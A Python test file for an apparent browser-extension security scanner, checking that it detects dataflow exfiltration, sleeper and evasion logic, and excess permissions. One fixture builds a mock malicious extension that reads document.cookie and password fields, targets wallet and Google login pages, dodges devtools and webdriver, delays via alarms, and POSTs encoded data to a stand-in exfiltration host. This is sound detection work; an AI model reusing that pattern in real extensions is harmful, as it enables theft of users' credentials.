"""Tests for advanced static intelligence (dataflow, sleeper/evasion, least-privilege)."""

from __future__ import annotations

import json
import zipfile
from pathlib import Path

from extwatch.advanced_analysis import analyze_advanced
from extwatch.diff import diff_files
from extwatch.manifest import load_manifest
from extwatch.scoring import calculate_risk_score
from extwatch.static_analysis import analyze_package, diff_code_analysis
from extwatch.unpack import unpack


def _build_zip(path: Path, files: list[tuple[str, str]]) -> Path:
    with zipfile.ZipFile(path, "w") as zf:
        for name, content in files:
            zf.writestr(name, content)
    return path


def test_cross_context_dataflow_and_sleeper_and_privilege_audit(tmp_path: Path) -> None:
    ext_path = _build_zip(
        tmp_path / "risky-demo.zip",
        [
            (
                "manifest.json",
                json.dumps(
                    {
                        "manifest_version": 3,
                        "name": "Demo Risky",
                        "version": "1.0.0",
                        "permissions": ["cookies", "history", "debugger", "alarms"],
                        "host_permissions": ["<all_urls>"],
                    }
                ),
            ),
            (
                "content.js",
                (
                    "const targets = ['metamask.io', 'accounts.google.com'];\n"
                    "if (window.outerWidth - window.innerWidth > 160 || navigator.webdriver) {}\n"
                    "const pwd = document.querySelectorAll('input[type=\"password\"]');\n"
                    "chrome.runtime.sendMessage({ pwdCount: pwd.length, ck: document.cookie });\n"
                ),
            ),
            (
                "background.js",
                (
                    "chrome.alarms.create('later', { delayInMinutes: 1440 });\n"
                    "chrome.runtime.onMessage.addListener((m) => {\n"
                    "  const body = btoa(JSON.stringify(m));\n"
                    "  fetch('https://exfil.example.invalid/collect', { method: 'POST', body });\n"
                    "});\n"
                ),
            ),
        ],
    )

    with unpack(ext_path) as pkg:
        manifest = load_manifest(pkg)
        code_res = analyze_package(pkg)
        adv = analyze_advanced(pkg, manifest, code_res)

    # 1. Cross-context dataflow chain detected
    cross_chains = [c for c in adv.dataflow_chains if c.chain_type == "cross_context"]
    assert len(cross_chains) >= 1
    assert cross_chains[0].source_file == "content.js"
    assert cross_chains[0].sink_file == "background.js"
    assert cross_chains[0].sink_kind == "fetch"

    # 2. Sleeper & anti-analysis signals detected
    rule_names = {s.rule_name for s in adv.sleeper_signals}
    assert "long_alarm_delay" in rule_names
    assert "devtools_evasion_check" in rule_names
    assert "automation_webdriver_check" in rule_names
    assert "high_value_target_list" in rule_names

    # 3. Least-privilege audit flags unused cookies/history/debugger + shadow password_attribute_selector
    assert adv.privilege_audit is not None
    assert set(adv.privilege_audit.unused_declared_permissions) == {"cookies", "history", "debugger"}
    assert "password_attribute_selector" in adv.privilege_audit.shadow_capabilities
    assert adv.privilege_audit.hygiene_score < 60

    # 4. Scoring integrates all three advanced signals
    score = calculate_risk_score(current_code_analysis=code_res, advanced_analysis=adv)
    rules_scored = {c.rule_name for c in score.breakdown}
    assert "taint_exfiltration_chain" in rules_scored
    assert "sleeper_evasion_logic" in rules_scored
    assert "over_privileged_staged_permissions" in rules_scored
    assert score.is_alert is True
    assert score.score >= 55


def test_clean_extension_has_high_hygiene_and_no_chains(tmp_path: Path) -> None:
    ext_path = _build_zip(
        tmp_path / "clean.zip",
        [
            (
                "manifest.json",
                json.dumps(
                    {
                        "manifest_version": 3,
                        "name": "Clean Helper",
                        "version": "1.0.0",
                        "permissions": ["storage"],
                    }
                ),
            ),
            ("bg.js", "chrome.storage.local.set({ ok: true });\n"),
        ],
    )

    with unpack(ext_path) as pkg:
        manifest = load_manifest(pkg)
        code_res = analyze_package(pkg)
        adv = analyze_advanced(pkg, manifest, code_res)

    assert adv.dataflow_chains == []
    assert adv.sleeper_signals == []
    assert adv.privilege_audit is not None
    assert adv.privilege_audit.unused_declared_permissions == []
    assert adv.privilege_audit.hygiene_score == 100


def test_demo_extension_generator_v1_to_v2_diff(tmp_path: Path) -> None:
    from demo.generate_demo_extension import build_demo_extensions

    v1, v2 = build_demo_extensions(tmp_path)
    pdiff = diff_files(v1, v2)
    with unpack(v1) as pkg1, unpack(v2) as pkg2:
        c1 = analyze_package(pkg1)
        c2 = analyze_package(pkg2)
        m2 = load_manifest(pkg2)
        adv2 = analyze_advanced(pkg2, m2, c2)
        cdiff = diff_code_analysis(c1, c2)

    score = calculate_risk_score(
        package_diff=pdiff,
        code_diff=cdiff,
        current_code_analysis=c2,
        advanced_analysis=adv2,
    )
    assert score.risk_level == "CRITICAL"
    assert score.is_alert is True
    assert len(adv2.dataflow_chains) >= 1
    assert len(adv2.sleeper_signals) >= 4


def test_dashboard_report_download_endpoint(tmp_path: Path) -> None:
    import io
    from fastapi.testclient import TestClient
    from extwatch.dashboard import create_app

    app = create_app(tmp_path / "dash_dl.db")
    client = TestClient(app)

    ext_path = _build_zip(
        tmp_path / "sample.zip",
        [
            ("manifest.json", json.dumps({"manifest_version": 3, "name": "Sample", "version": "1.2.3"})),
            ("bg.js", "console.log('ok');"),
        ],
    )
    res_up = client.post(
        "/api/upload",
        files={"file": ("sample.zip", io.BytesIO(ext_path.read_bytes()), "application/zip")},
        data={"use_ai": "false"},
    )
    assert res_up.status_code == 200
    assert "advanced_analysis" in res_up.json()

    ext_id = res_up.json()["extension_id"]
    res_dl = client.get(f"/api/extensions/{ext_id}/report")
    assert res_dl.status_code == 200
    assert "attachment;" in res_dl.headers.get("content-disposition", "")
    assert res_dl.json()["version"] == "1.2.3"
